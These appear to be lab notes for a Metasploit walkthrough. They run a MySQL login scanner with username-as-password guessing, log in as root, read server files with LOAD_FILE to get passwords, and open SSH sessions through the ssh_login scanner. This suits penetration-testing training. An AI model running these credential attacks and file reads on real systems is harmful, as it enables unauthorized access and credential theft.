## Using Metasploit command to show that open ports are saved to database:  

From the _msfconsole_, after running a nmap scan, use _services_ to view the open ports. To save this to your database, use 

```  
services [ip you scanned] -o [output path]  
```
---
Since we can see mysql is open on tcp port 3306, we're going to try to find an auxiliary scanner module for MySQL logins. To do so, type:

```
search mysql
```

---

Now that you've found and decided on a module, to use it type:
```
use [paste scanner name here] 
```
This should bring you into the tool. Type _options_ to see editable settings.  
The settings you're going to want to change are RHOSTS, to do so simply type:
```
set RHOSTS [ip of target]
``` 
Change USER_AS_PASS to "true" 
```
set user_as_pass true
```

Now simply type _exploit_ and it should exploit this target

---

Open a new terminal in kali and log in to the sql server:
```
mysql -u root -ppassword -h ip-target1
```
To view passwords accessible from root use 
```
SELECT LOAD_FILE('/filefolder/name');
```

---

## logging in with ssh

from msfconsole, use the search function to find a ssh scanner (I went with _auxiliary(scanner/ssh/ssh_login)_ for this project)  
Change any options necessary  
run  
To view current open sessions, use the _sessions_ command  
To select an open connection: _sessions -i [session number]_  
### SSH will not let you know it has connected, to check if it has, use ls, whoami, or id and it should print an output